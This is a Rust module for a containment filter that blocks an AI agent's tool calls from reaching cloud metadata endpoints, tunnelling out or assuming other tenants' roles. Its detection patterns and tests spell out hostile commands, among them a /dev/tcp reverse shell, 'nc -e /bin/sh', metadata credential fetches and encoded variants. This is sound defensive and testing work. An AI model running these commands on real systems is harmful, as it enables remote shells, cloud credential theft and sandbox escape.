use std::sync::OnceLock;

use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::policy::is_shell_tool;

pub const CONTAINMENT_SCAN_LIMIT: usize = 65_536;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize, specta::Type)]
#[serde(rename_all = "kebab-case")]
pub enum ContainmentClass {
    Imds,
    EgressEvasion,
    CrossTenant,
    Unparseable,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ContainmentHit {
    pub class: ContainmentClass,
    pub label: String,
}

impl ContainmentHit {
    pub fn deny_reason(&self, tool_name: &str) -> String {
        format!(
            "Tool \"{tool_name}\" was blocked by the containment rail ({:?}: {}). \
             This rail cannot be lifted in any permission mode.",
            self.class, self.label
        )
    }
}

struct EscapeRule {
    class: ContainmentClass,
    pattern: Regex,
    label: &'static str,
}

fn escape_rules() -> &'static [EscapeRule] {
    static RULES: OnceLock<Vec<EscapeRule>> = OnceLock::new();
    RULES.get_or_init(|| {
        vec![
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"\b169\.254\.169\.254\b").unwrap(),
                label: "link-local cloud metadata IPv4 169.254.169.254",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(
                    r"(?i)(?:\b(?:2852039166|0xa9fea9fe|0xa9\.0xfe\.0xa9\.0xfe|0251\.0376\.0251\.0376|025177524776)\b|:ffff:a9fe:a9fe\b)",
                )
                .unwrap(),
                label: "encoded cloud metadata IPv4 169.254.169.254",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(
                    r"(?i)(?:\b(?:169\.254\.170\.2|2852039170|0xa9feaa02)\b|:ffff:a9fe:aa02\b)",
                )
                .unwrap(),
                label: "ECS task-credentials IPv4 169.254.170.2",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(
                    r"(?i)(?:\b(?:169\.254\.170\.23|2852039191|0xa9feaa17)\b|:ffff:a9fe:aa17\b)",
                )
                .unwrap(),
                label: "EKS pod-identity IPv4 169.254.170.23",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(
                    r"(?i)(?:\b(?:100\.100\.100\.200|1684301000|0x646464c8)\b|:ffff:6464:64c8\b)",
                )
                .unwrap(),
                label: "Alibaba metadata IPv4 100.100.100.200",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(
                    r"(?i)(?:\b(?:192\.0\.0\.192|3221225664|0xc00000c0)\b|:ffff:c000:0*c0\b)",
                )
                .unwrap(),
                label: "OCI metadata IPv4 192.0.0.192",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)\bfd00:ec2::254\b").unwrap(),
                label: "AWS IMDS IPv6 fd00:ec2::254",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)\bmetadata\.google\.internal\b").unwrap(),
                label: "GCP metadata hostname metadata.google.internal",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)\bmetadata\.goog\b").unwrap(),
                label: "GCP metadata hostname metadata.goog",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)\bmetadata\.azure\.com\b").unwrap(),
                label: "Azure metadata hostname metadata.azure.com",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/latest/meta-data").unwrap(),
                label: "EC2 IMDS meta-data path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/latest/api/token").unwrap(),
                label: "EC2 IMDSv2 token path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/computeMetadata/v1").unwrap(),
                label: "GCP computeMetadata/v1 path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/metadata/identity/oauth2/token").unwrap(),
                label: "Azure IMDS identity token path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)/opc/v2").unwrap(),
                label: "OCI IMDS opc/v2 path",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)AWS_CONTAINER_CREDENTIALS_RELATIVE_URI").unwrap(),
                label: "AWS_CONTAINER_CREDENTIALS_RELATIVE_URI",
            },
            EscapeRule {
                class: ContainmentClass::Imds,
                pattern: Regex::new(r"(?i)AWS_CONTAINER_CREDENTIALS_FULL_URI").unwrap(),
                label: "AWS_CONTAINER_CREDENTIALS_FULL_URI",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(
                    r"(?is)\bssh\b.*\b(?:LocalForward|RemoteForward|DynamicForward)\b",
                )
                .unwrap(),
                label: "ssh tunnel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?is)\bssh\b.*ProxyCommand").unwrap(),
                label: "ssh ProxyCommand",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bngrok\b").unwrap(),
                label: "ngrok",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bcloudflared\s+tunnel\b").unwrap(),
                label: "cloudflared tunnel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bchisel\b").unwrap(),
                label: "chisel",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\biodine\b").unwrap(),
                label: "iodine",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bdnscat").unwrap(),
                label: "dnscat",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?i)\bproxychains").unwrap(),
                label: "proxychains",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?is)\b(?:nc|ncat)\b.*\s-e(?:\s|$)").unwrap(),
                label: "nc -e",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?is)\bncat\b.*--(?:exec|sh-exec)\b").unwrap(),
                label: "ncat --exec",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"/dev/tcp/").unwrap(),
                label: "/dev/tcp/",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"/dev/udp/").unwrap(),
                label: "/dev/udp/",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(r"(?s)\bcurl\b.*\s-x(?:\s|$|=|\S)").unwrap(),
                label: "curl/wget proxy or resolve flag",
            },
            EscapeRule {
                class: ContainmentClass::EgressEvasion,
                pattern: Regex::new(
                    r"(?is)\b(?:curl|wget)\b.*(?:--socks5\b|--connect-to\b|--resolve\b|--doh-url\b)",
                )
                .unwrap(),
                label: "curl/wget proxy or resolve flag",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\baws\b.*\bsts\b.*\bassume-role\b").unwrap(),
                label: "aws sts assume-role",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?i)assume[-_]role\b").unwrap(),
                label: "assume-role",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?i)--role-arn\b").unwrap(),
                label: "--role-arn",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bgcloud\b.*impersonate-service-account\b").unwrap(),
                label: "gcloud impersonate-service-account",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(
                    r"(?is)\baz\b.*\baccount\b.*\bget-access-token\b.*--tenant\b",
                )
                .unwrap(),
                label: "az account get-access-token --tenant",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bkubectl\b.*\bcreate\s+token\b").unwrap(),
                label: "kubectl create token",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bkubectl\b.*--as(?:=|\s)").unwrap(),
                label: "kubectl --as=",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?i)\bUse-STSRole\b").unwrap(),
                label: "Use-STSRole",
            },
            EscapeRule {
                class: ContainmentClass::CrossTenant,
                pattern: Regex::new(r"(?is)\bGet-AzAccessToken\b.*-TenantId\b").unwrap(),
                label: "Get-AzAccessToken -TenantId",
            },
        ]
    })
}

fn is_ssh_command_token(token: &str) -> bool {
    let base = token
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(token)
        .to_ascii_lowercase();
    let stem = base.strip_suffix(".exe").unwrap_or(&base);
    stem == "ssh"
}

fn ssh_short_flag_status(token: &str) -> (bool, bool) {
    if !token.starts_with('-') || token.starts_with("--") || token.len() < 2 {
        return (false, false);
    }
    let chars: Vec<char> = token[1..].chars().collect();
    for (idx, &ch) in chars.iter().enumerate() {
        if matches!(ch, 'D' | 'L' | 'R' | 'W') {
            return (true, false);
        }
        if matches!(
            ch,
            'B' | 'b'
                | 'c'
                | 'E'
                | 'e'
                | 'F'
                | 'I'
                | 'i'
                | 'J'
                | 'l'
                | 'm'
                | 'O'
                | 'o'
                | 'p'
                | 'Q'
                | 'S'
                | 'w'
        ) {
            return (false, idx + 1 == chars.len());
        }
        if !ch.is_ascii_alphanumeric() {
            return (false, false);
        }
    }
    (false, false)
}

fn matches_ssh_tunnel_depth(text: &str, depth: usize) -> bool {
    if depth > 3 {
        return false;
    }

    let chars: Vec<char> = text.chars().collect();
    let mut segments: Vec<Vec<String>> = Vec::new();
    let mut current_seg: Vec<String> = Vec::new();
    let mut current_tok = String::new();
    let mut in_tok = false;
    let mut nested_quoted: Vec<String> = Vec::new();
    let mut i = 0usize;

    while i < chars.len() {
        let ch = chars[i];
        if ch == '\'' || ch == '"' {
            let closer = ch;
            i += 1;
            let mut inner = String::new();
            while i < chars.len() {
                let next = chars[i];
                if closer == '"' && next == '\\' && i + 1 < chars.len() {
                    inner.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                if next == closer {
                    i += 1;
                    break;
                }
                inner.push(next);
                i += 1;
            }
            if inner.chars().any(char::is_whitespace) {
                nested_quoted.push(inner.clone());
            }
            current_tok.push_str(&inner);
            in_tok = true;
            continue;
        }
        if matches!(ch, ';' | '|' | '&' | '\n' | '\r' | '(' | ')' | '`') {
            if in_tok {
                current_seg.push(std::mem::take(&mut current_tok));
                in_tok = false;
            }
            if !current_seg.is_empty() {
                segments.push(std::mem::take(&mut current_seg));
            }
            i += 1;
            continue;
        }
        if ch.is_whitespace() {
            if in_tok {
                current_seg.push(std::mem::take(&mut current_tok));
                in_tok = false;
            }
            i += 1;
            continue;
        }
        current_tok.push(ch);
        in_tok = true;
        i += 1;
    }

    if in_tok {
        current_seg.push(current_tok);
    }
    if !current_seg.is_empty() {
        segments.push(current_seg);
    }

    for seg in &segments {
        let Some(ssh_idx) = seg.iter().position(|tok| is_ssh_command_token(tok)) else {
            continue;
        };
        let mut arg_idx = ssh_idx + 1;
        while arg_idx < seg.len() {
            let tok = &seg[arg_idx];
            let (is_tunnel, consumes_next) = ssh_short_flag_status(tok);
            if is_tunnel {
                return true;
            }
            arg_idx += if consumes_next { 2 } else { 1 };
        }
    }

    nested_quoted
        .iter()
        .any(|sub| matches_ssh_tunnel_depth(sub, depth + 1))
}

fn matches_ssh_tunnel(text: &str) -> bool {
    matches_ssh_tunnel_depth(text, 0)
}

fn matches_curl_wget_proxy_flag(text: &str) -> bool {
    static CURL_WGET: OnceLock<Regex> = OnceLock::new();
    static PROXY_FLAG: OnceLock<Regex> = OnceLock::new();

    let curl_wget = CURL_WGET.get_or_init(|| Regex::new(r"(?i)\b(?:curl|wget)\b").unwrap());
    let proxy_flag =
        PROXY_FLAG.get_or_init(|| Regex::new(r"(?i)--proxy(?:\s|=(?P<val>\S*)|$)").unwrap());

    let Some(cmd_match) = curl_wget.find(text) else {
        return false;
    };
    let tail = &text[cmd_match.end()..];
    for caps in proxy_flag.captures_iter(tail) {
        let is_off = caps
            .name("val")
            .is_some_and(|m| m.as_str().eq_ignore_ascii_case("off"));
        if !is_off {
            return true;
        }
    }
    false
}

fn hex_nibble(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn decode_once(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0usize;

    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 1]), hex_nibble(bytes[i + 2])) {
                out.push(char::from((hi << 4) | lo));
                i += 3;
                continue;
            }
        }
        if bytes[i] == b'\\'
            && i + 3 < bytes.len()
            && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X')
        {
            if let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 2]), hex_nibble(bytes[i + 3])) {
                out.push(char::from((hi << 4) | lo));
                i += 4;
                continue;
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    out
}

fn decode_all(text: &str) -> String {
    let mut current = text.to_string();
    for _ in 0..3 {
        let next = decode_once(&current);
        if next == current {
            break;
        }
        current = next;
    }
    current
}

pub fn is_mcp_tool_name(tool_name: &str) -> bool {
    let lower = tool_name.trim().to_ascii_lowercase();
    lower == "mcp"
        || lower.starts_with("mcp_")
        || lower.starts_with("mcp:")
        || lower.starts_with("mcp/")
}

pub fn is_web_tool_name(tool_name: &str) -> bool {
    let lower = tool_name.trim().to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "web_fetch"
            | "web_search"
            | "browser_open"
            | "browser_snapshot"
            | "browser_click"
            | "browser_type"
            | "browser_scroll"
            | "browser_screenshot"
            | "browser_close"
    )
}

enum ExtractedPayload {
    Skip,
    Ready { text: String },
    Unparseable(String),
}

fn extract_payload(tool_name: &str, args_json: &Value) -> ExtractedPayload {
    if is_shell_tool(tool_name) {
        let Some(obj) = args_json.as_object() else {
            return ExtractedPayload::Unparseable("unparseable shell arguments".to_string());
        };
        let normalized_tool = tool_name.trim().to_ascii_lowercase();
        let extracted = if normalized_tool == "terminal_signal" {
            Some(
                obj.get("action")
                    .or_else(|| obj.get("signal"))
                    .and_then(Value::as_str)
                    .unwrap_or(""),
            )
        } else if normalized_tool == "terminal_open" {
            Some(obj.get("command").and_then(Value::as_str).unwrap_or(""))
        } else if normalized_tool == "terminal_send_input" {
            Some(obj.get("text").and_then(Value::as_str).unwrap_or(""))
        } else {
            obj.get("command").and_then(Value::as_str)
        };
        let Some(command) = extracted else {
            return ExtractedPayload::Unparseable(
                "missing or non-string shell command".to_string(),
            );
        };
        if command.len() > CONTAINMENT_SCAN_LIMIT {
            return ExtractedPayload::Unparseable(format!(
                "command exceeds containment scan limit ({} > {CONTAINMENT_SCAN_LIMIT} bytes)",
                command.len()
            ));
        }
        return ExtractedPayload::Ready {
            text: command.to_string(),
        };
    }

    if is_web_tool_name(tool_name) {
        if !args_json.is_object() {
            return ExtractedPayload::Unparseable("unparseable web tool arguments".to_string());
        }
        let Ok(serialized) = serde_json::to_string(args_json) else {
            return ExtractedPayload::Unparseable("failed to serialize web arguments".to_string());
        };
        if serialized.len() > CONTAINMENT_SCAN_LIMIT {
            return ExtractedPayload::Unparseable(format!(
                "web arguments exceed containment scan limit ({} > {CONTAINMENT_SCAN_LIMIT} bytes)",
                serialized.len()
            ));
        }
        return ExtractedPayload::Ready { text: serialized };
    }

    if is_mcp_tool_name(tool_name) {
        let Some(obj) = args_json.as_object() else {
            return ExtractedPayload::Unparseable("unparseable MCP arguments".to_string());
        };
        if let Some(inner_args) = obj.get("arguments") {
            if !inner_args.is_object() {
                return ExtractedPayload::Unparseable(
                    "MCP arguments field must be a JSON object".to_string(),
                );
            }
        }
        let Ok(serialized) = serde_json::to_string(args_json) else {
            return ExtractedPayload::Unparseable("failed to serialize MCP arguments".to_string());
        };
        if serialized.len() > CONTAINMENT_SCAN_LIMIT {
            return ExtractedPayload::Unparseable(format!(
                "MCP arguments exceed containment scan limit ({} > {CONTAINMENT_SCAN_LIMIT} bytes)",
                serialized.len()
            ));
        }
        let identity = format!("{tool_name} {serialized}");
        return ExtractedPayload::Ready { text: identity };
    }

    ExtractedPayload::Skip
}

pub fn screen_containment(tool_name: &str, args_json: &Value) -> Result<(), ContainmentHit> {
    let raw = match extract_payload(tool_name, args_json) {
        ExtractedPayload::Skip => return Ok(()),
        ExtractedPayload::Unparseable(detail) => {
            return Err(ContainmentHit {
                class: ContainmentClass::Unparseable,
                label: detail,
            });
        }
        ExtractedPayload::Ready { text } => text,
    };
    let decoded = decode_all(&raw);

    for rule in escape_rules() {
        if rule.pattern.is_match(&raw) || rule.pattern.is_match(&decoded) {
            return Err(ContainmentHit {
                class: rule.class,
                label: rule.label.to_string(),
            });
        }
    }

    if matches_ssh_tunnel(&raw) || matches_ssh_tunnel(&decoded) {
        return Err(ContainmentHit {
            class: ContainmentClass::EgressEvasion,
            label: "ssh tunnel".to_string(),
        });
    }

    if matches_curl_wget_proxy_flag(&raw) || matches_curl_wget_proxy_flag(&decoded) {
        return Err(ContainmentHit {
            class: ContainmentClass::EgressEvasion,
            label: "curl/wget proxy or resolve flag".to_string(),
        });
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    #[test]
    fn blocks_imds_across_shell_web_and_mcp() {
        let cases = [
            (
                "shell",
                json!({ "command": "curl http://169.254.169.254/latest/meta-data/" }),
            ),
            (
                "shell",
                json!({ "command": "wget http://metadata.google.internal/computeMetadata/v1/" }),
            ),
            (
                "shell",
                json!({ "command": "curl http://[fd00:ec2::254]/latest/api/token" }),
            ),
            (
                "web_fetch",
                json!({ "url": "http://169.254.169.254/metadata/identity/oauth2/token" }),
            ),
            (
                "mcp__http_fetch",
                json!({ "arguments": { "url": "169.254.170.2" } }),
            ),
        ];

        for (tool, args) in cases {
            let err = screen_containment(tool, &args).unwrap_err();
            assert_eq!(err.class, ContainmentClass::Imds, "tool={tool} args={args}");
        }
    }

    #[test]
    fn blocks_egress_evasion_and_allows_benign_curl_post_and_proxy_off() {
        let blocked = [
            "ssh -D 1080 user@bastion",
            "ssh -NL 8080:internal:80 user@bastion",
            "ssh -o ProxyCommand='nc %h %p' host",
            "ngrok http 3000",
            "cloudflared tunnel --url http://localhost:3000",
            "nc 10.0.0.1 4444 -e /bin/sh",
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "curl -x http://proxy:8080 https://example.com",
            "curl --proxy http://proxy:8080 https://example.com",
            "wget --socks5 127.0.0.1:9050 https://example.com",
        ];
        for cmd in blocked {
            let err = screen_containment("shell", &json!({ "command": cmd })).unwrap_err();
            assert_eq!(err.class, ContainmentClass::EgressEvasion, "cmd={cmd}");
        }

        assert!(screen_containment(
            "shell",
            &json!({ "command": "curl -X POST https://api.example.com/health" })
        )
        .is_ok());
        assert!(screen_containment(
            "shell",
            &json!({ "command": "wget --proxy=off https://example.com/file.tar.gz" })
        )
        .is_ok());
    }

    #[test]
    fn blocks_cross_tenant_escalation() {
        let blocked = [
            "aws sts assume-role --role-arn arn:aws:iam::123456789012:role/Admin",
            "gcloud auth print-access-token --impersonate-service-account=admin@proj.iam.gserviceaccount.com",
            "az account get-access-token --tenant 00000000-0000-0000-0000-000000000000",
            "kubectl create token admin -n kube-system",
            "kubectl get secrets --as=system:admin",
            "Use-STSRole -RoleArn arn:aws:iam::123:role/Admin",
            "Get-AzAccessToken -TenantId 11111111-1111-1111-1111-111111111111",
        ];
        for cmd in blocked {
            let err = screen_containment("shell", &json!({ "command": cmd })).unwrap_err();
            assert_eq!(err.class, ContainmentClass::CrossTenant, "cmd={cmd}");
        }
    }

    #[test]
    fn decodes_percent_and_hex_obfuscation_up_to_three_rounds() {
        // Double-encoded "169.254.169.254" (%2531%2536%2539...)
        let encoded = "curl http://%2531%2536%2539.254.169.254/latest/meta-data";
        let err = screen_containment("shell", &json!({ "command": encoded })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Imds);

        // Hex-escaped "/dev/tcp/"
        let hex_cmd = r"echo hi > \x2fdev\x2ftcp\x2f1.2.3.4/80";
        let err = screen_containment("shell", &json!({ "command": hex_cmd })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::EgressEvasion);
    }

    #[test]
    fn fails_closed_on_oversized_or_malformed_payloads() {
        let oversized = "a".repeat(CONTAINMENT_SCAN_LIMIT + 1);
        let err = screen_containment("shell", &json!({ "command": oversized })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("shell", &json!({ "cmd": "ls" })).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("shell", &json!("not-an-object")).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("mcp__tool", &json!({ "arguments": ["not-an-object"] }))
            .unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        let err = screen_containment("web_fetch", &json!("https://example.com")).unwrap_err();
        assert_eq!(err.class, ContainmentClass::Unparseable);

        // Non-containment FS tools pass cleanly.
        assert!(screen_containment("read_file", &json!({ "path": "README.md" })).is_ok());
    }

    #[test]
    fn blocks_padded_and_encoded_imds_and_reordered_ssh_tunnel_flags() {
        let padding = "x".repeat(120);
        let imds_cases = [
            format!("curl -H \"X-Pad: {padding}\" http://169.254.169.254/"),
            "curl http://2852039166/".to_string(),
            "curl http://0xa9fea9fe/".to_string(),
            "curl http://[::ffff:169.254.169.254]/".to_string(),
            "curl http://[::ffff:a9fe:a9fe]/".to_string(),
            "curl http://2852039170/".to_string(),
            "python -c 'import urllib.request; print(urllib.request.urlopen(\"http://169.254.169.254/\").read())'".to_string(),
            "echo metadata.google.internal | xargs curl".to_string(),
        ];
        for cmd in imds_cases {
            let err = screen_containment("shell", &json!({ "command": cmd })).unwrap_err();
            assert_eq!(err.class, ContainmentClass::Imds, "cmd={cmd}");
        }

        let ssh_blocked = [
            "ssh -p 2222 -D 1080 host",
            "ssh user@host -L 8080:127.0.0.1:80",
            "ssh -i ~/.ssh/id_ed25519 -p 2222 -R 9000:localhost:22 user@bastion",
            "/usr/bin/ssh -p 22 -W 10.0.0.1:22 bastion",
            "ssh.exe -p 2222 -D1080 host",
            "bash -c \"ssh -p 2222 -D 1080 host\"",
        ];
        for cmd in ssh_blocked {
            let err = screen_containment("shell", &json!({ "command": cmd })).unwrap_err();
            assert_eq!(err.class, ContainmentClass::EgressEvasion, "cmd={cmd}");
        }

        // MCP payload containing reordered ssh tunnel args is also caught.
        let mcp_ssh = screen_containment(
            "mcp__exec",
            &json!({ "arguments": { "cmd": "ssh -p 2222 -D 1080 host" } }),
        )
        .unwrap_err();
        assert_eq!(mcp_ssh.class, ContainmentClass::EgressEvasion);

        // Benign ssh commands without tunnel flags pass cleanly.
        for benign in [
            "ssh -p 2222 -i key.pem user@host ls -la",
            "ssh -v -t user@host whoami",
            "ssh -i /tmp/My-L-Key.pem user@host uptime",
        ] {
            assert!(
                screen_containment("shell", &json!({ "command": benign })).is_ok(),
                "expected benign ssh allowed: {benign}"
            );
        }
    }
}
